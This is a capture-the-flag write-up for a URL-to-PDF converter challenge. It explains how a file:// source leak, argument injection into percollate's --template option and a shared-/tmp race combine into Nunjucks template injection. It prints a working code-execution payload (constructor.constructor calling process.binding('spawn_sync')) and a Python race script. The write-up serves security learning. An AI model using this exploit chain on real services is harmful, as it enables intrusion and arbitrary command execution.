# Farewell, #include — solarfish (500 pts)

**Flag:** `NHNC{Farewell, my friend, promise me you won't find another 0days next time._>>36a3c44362354dcfa812192f137fd0a6}`

## Challenge

> more features this time... but it's absolutely not that easy.
>
> Instancer: `http://txg.chal2.teagod.tech:8988/`
>
> execute `/readflag` to know how to get the flag.

No handout — a pure live web service, spawned per-team by an instancer (PoW-gated `/create`).
This is the direct sequel to the solved `solarfish/#include` (500 pts, instancer at
`:8722`): same family of URL-to-PDF converter, "more features this time" per the prompt, and the
goal is explicitly to reach `/readflag` (a setuid-root helper) rather than just leak source.

## Recon

- The instancer root serves a PoW challenge + `/create` form; solving the PoW and POSTing
  `pow_nonce` returns a per-team app URL, then polling that URL until it serves the "PDF
  Converter" page confirms the instance is ready. (See `create_instance()` in the solve scripts.)
- **Reused the predecessor's `file://` LFI** immediately instead of re-discovering it: the
  original `#include` bug was `POST /convert url=file:///proc/self/cwd/server.js` disclosing the
  app's own Node source via the PDF's rendered text. The same trick worked here and paid off
  much more, because "more features" means more server code to read:
  - The disclosed `server.js` shows **three converter backends** now (not one), selected by a
    `converter` form field: at least `markdown-pdf` (renders Markdown via a headless-Chromium
    pipeline) and `lite-pdf` (shells out to the `percollate` CLI to turn a URL into a PDF).
  - All converters share a **single working directory, `/tmp/output/`**, for their intermediate
    files.
  - The disclosed `/readflag.c` (or its help text, reached the same way) revealed the flag isn't
    just sitting in a file — the setuid binary requires an exact invocation: **`/readflag give me
    the flag`**. Any other argument list/usage refuses.
- With source in hand, the session deliberately did **not** grind the live instance further; it
  reasoned about the disclosed code for the RCE primitive first, per the operator's explicit
  steer ("analyse everything locally, prove RCE against the source, then fire against one live
  instance") — live instances are time-limited and shouldn't be burned on trial-and-error.

## Vulnerability / key insight

This challenge chains **three separate primitives**, each individually mundane, into RCE. The
general lesson in each:

1. **`file://` LFI (inherited)** — same missing-scheme-allowlist bug as the predecessor: a
   "render this URL" feature that hands the URL straight to a real browser/PDF engine without
   restricting the scheme discloses local files trivially via `file://`.

2. **Argument injection via a hand-rolled CLI wrapper** — the `lite-pdf` converter takes the
   user-supplied `url` field, splits it on whitespace, and passes the resulting tokens straight
   through to the `percollate` command line (`percollate pdf <tokens...>`). Percollate is a
   normal CLI tool that accepts flags like `--output`, `--template`, `--title`, `--css` in
   addition to positional URLs. Because the wrapper never separates "user data" from "CLI
   options" (no `--` terminator, no allowlist of the URL token only), **anything the user submits
   that starts with `--` is parsed by percollate as an option, not as a URL** — classic **argument
   injection**, the same bug class as `tar`/`rsync`/`git` "wildcard becomes a flag" tricks, just
   against a Node CLI wrapper instead of a shell glob. Here, that lets the request supply
   `--template=<path>`, redirecting percollate's page-template file to an attacker-chosen path
   on disk.

3. **Cross-converter shared-`/tmp` race → SSTI** — percollate renders its output through a
   **Nunjucks** template (that's how `--template=<file>` is meaningful: it's a Nunjucks template
   file, not a static HTML file). The `markdown-pdf` converter, when asked to render
   attacker-controlled Markdown, writes its intermediate HTML to a **fixed, predictable path**:
   `/tmp/output/_temp.html` — then hands that path to Chromium to render, then deletes it. Both
   converters share the same `/tmp/output/` directory because they're all one Express app on one
   filesystem. So: **fire a `markdown-pdf` conversion with attacker Markdown (which briefly
   materializes `/tmp/output/_temp.html` on disk with content we chose), and — while that file
   exists — fire a `lite-pdf` conversion with `--template=/tmp/output/_temp.html`.** Percollate
   then loads *our* Markdown-turned-HTML as its Nunjucks template and evaluates any Nunjucks
   expressions embedded in it, **with `autoescape` off** (typical for a template meant to *emit*
   HTML). Any `{{ ... }}` in the raced-in file is evaluated as a live template expression against
   the render context, not printed literally.
   - This is a TOCTOU-style race: the file only exists for a short window while Chromium (started
     by `markdown-pdf`) is busy rendering it. The reproducer widens that window by embedding a
     JS busy-loop (`while (Date.now() < end) {}`) in the raced-in HTML/Markdown, keeping the
     `markdown-pdf` request (and therefore the temp file) alive for ~4.5 seconds while the
     `lite-pdf`/percollate request is fired repeatedly against the same path.
   - Nunjucks with `autoescape:false` and no sandboxed context is a known SSTI-to-RCE primitive:
     any object reachable in the template context has a `.constructor` (its class/prototype),
     and `.constructor.constructor` is JavaScript's `Function` constructor — calling it with a
     string body compiles and returns an arbitrary function, exactly like Python's
     `"".__class__.__mro__` sandbox-escape gadget chains. From inside that function, Node's
     internal `process.binding('spawn_sync').spawn({...})` (a low-level, always-present binding
     that predates the more commonly hooked `child_process` module) executes an arbitrary
     program synchronously and returns its stdout/stderr — the payload used here:
     ```js
     items.constructor.constructor(
       "return process.binding('spawn_sync').spawn({file:'/readflag',
         args:['/readflag','give','me','the','flag'],
         stdio:[{type:'pipe',readable:true,writable:false},
                {type:'pipe',readable:false,writable:true},
                {type:'pipe',readable:false,writable:true}]}).output[1].toString()"
     )()
     ```
     `items` (or `title`, both work) is simply some object already present in percollate's
     Nunjucks render context — any object with a normal prototype chain works as the gadget
     root.

**General technique to remember:** any pipeline that (a) accepts URLs/content and dispatches to
**multiple** internal converters/renderers that (b) share **mutable scratch space** (a common
temp directory, a shared cache, a shared upload folder) is a cross-feature race surface — one
converter's "attacker-controlled intermediate artifact" can become another converter's "trusted
input" if their namespaces collide. Combined with a CLI wrapper that fails to separate user data
from flags (no `--` terminator / no strict allowlist), and a template engine run with escaping
disabled, three individually low-severity issues compose into full RCE.

## Exploitation

1. **Solve the instancer PoW**, POST `/create`, poll the returned app URL until it serves the
   "PDF Converter" page (standard `create_instance()` helper, reused across both `#include` and
   this challenge's solve scripts).
2. **Confirm the `file://` LFI still works** (inherited from `#include`): `POST /convert
   url=file:///proc/self/cwd/server.js` returns a `%PDF` whose decoded text streams contain the
   full expanded server source — this is how the three-converter architecture, the shared
   `/tmp/output/` directory, and the `/readflag give me the flag` invocation requirement were all
   discovered, entirely offline against the disclosed source before touching the RCE path live.
3. **Prime the race**: `POST /convert` with `converter=markdown-pdf` and a `url=` pointing at
   attacker-controlled Markdown (served via a base64 data-echo helper like `httpbun.com/base64/`)
   containing an embedded `<script>` busy-loop, so the `_temp.html` Chromium is rendering stays
   on disk (and Chromium stays busy, keeping the request — and the file — alive) for several
   seconds. Fire this request on a background thread; don't wait for it.
4. **Race in the SSTI payload**: immediately (small sleep, then a tight loop of retries) `POST
   /convert` with `converter=lite-pdf` and `url=--template=/tmp/output/_temp.html
   http://127.0.0.1:3001/` (the loopback URL is the percollate positional argument; the injected
   `--template=` flag is the argument-injection payload). Because of step 1's argument-injection
   bug, percollate treats `--template=...` as an option, not part of the URL, and evaluates the
   Nunjucks file it now points at — which, if the timing lines up, is our step-3 Markdown-derived
   HTML, embedding the `items.constructor.constructor(...)` gadget from the Vulnerability
   section above.
5. Retry the race a handful of times (the reproducer loops up to 8 rounds); on success the
   returned PDF's text contains the `/readflag give me the flag` stdout — the flag string
   itself.

Final reproducer (`writeup/submission/solve/verify_race_solve.py`, pulled from
`solve/attempt-codex-03/verify_race_solve.py` — the minimal, fresh-instance version of the
broader `race_hammer_mdpdf_template.py` exploration script that first proved each primitive
individually: arithmetic Nunjucks evaluation, `process.version` disclosure, then the
`process.binding('spawn_sync')` RCE gadget):

```python
#!/usr/bin/env python3
"""Fresh reproducible solve for Farewell, #include.

Creates a fresh challenge instance, races mdpdf's known temporary HTML path into
percollate's injected --template option, and prints the flag returned by:

  /readflag give me the flag
"""

BASE = os.environ.get("TARGET_BASE", "http://txg.chal2.teagod.tech:8988/").rstrip("/") + "/"

def create_instance() -> str:
    # solve the instancer PoW, POST /create, poll returned app URL until ready
    ...

def start_mdpdf(app: str, round_no: int, payload: str, q: queue.Queue) -> threading.Thread:
    # POST /convert converter=markdown-pdf, url=<attacker markdown with JS busy-loop
    # that writes /tmp/output/_temp.html and keeps Chromium busy for ~4.5s>
    ...

def try_render(app: str, round_no: int) -> str | None:
    arg = "--template=/tmp/output/_temp.html http://127.0.0.1:3001/"
    r = requests.post(app + "convert", data={"converter": "lite-pdf", "url": arg}, timeout=50)
    # extract PDF text, regex NHNC{...} out of it
    ...

def main() -> int:
    app = create_instance()
    payload = (
        "RCE_PROBE_{{ items.constructor.constructor("
        "\"return process.binding('spawn_sync').spawn({file:'/readflag',"
        "args:['/readflag','give','me','the','flag'],"
        "stdio:[{type:'pipe',readable:true,writable:false},"
        "{type:'pipe',readable:false,writable:true},"
        "{type:'pipe',readable:false,writable:true}]}).output[1].toString()\""
        ")() }}"
    )
    for round_no in range(1, 9):
        thread = start_mdpdf(app, round_no, payload, q)
        time.sleep(0.03)
        flag = try_render(app, round_no)
        if flag:
            print(flag, flush=True)
            return 0
    print("no flag reproduced", flush=True)
    return 1
```

(Full script, including the pure-Python PDF stream/`ToUnicode` cmap decoder that avoids needing
`pdftotext` in the sandbox, is at `writeup/submission/solve/verify_race_solve.py`.)

## Flag + lesson

`NHNC{Farewell, my friend, promise me you won't find another 0days next time._>>36a3c44362354dcfa812192f137fd0a6}`

It worked because three individually-minor issues composed: (1) no scheme allowlist on a
"render this URL" feature let source disclosure happen for free (inherited bug, immediately
reused rather than rediscovered — always check whether a prior challenge in the same series/app
family already handed you a primitive); (2) a CLI wrapper that never separates user-controlled
data from CLI flags let a "URL" field become an arbitrary `percollate` option
(`--template=...`); (3) two converters sharing one scratch directory turned an
attacker-controlled intermediate artifact from converter A into "trusted" template input for
converter B, and that template engine ran with escaping off, giving full SSTI-to-RCE via the
JS `constructor.constructor` gadget. The reusable lesson: read the disclosed source fully before
attacking live — the flag-invocation quirk (`/readflag give me the flag`, not bare `/readflag`)
and the shared-`/tmp` race were both only visible in the source, not guessable from black-box
probing; and race conditions between "different features of the same app" are a real, findable
bug class whenever they share mutable filesystem state.
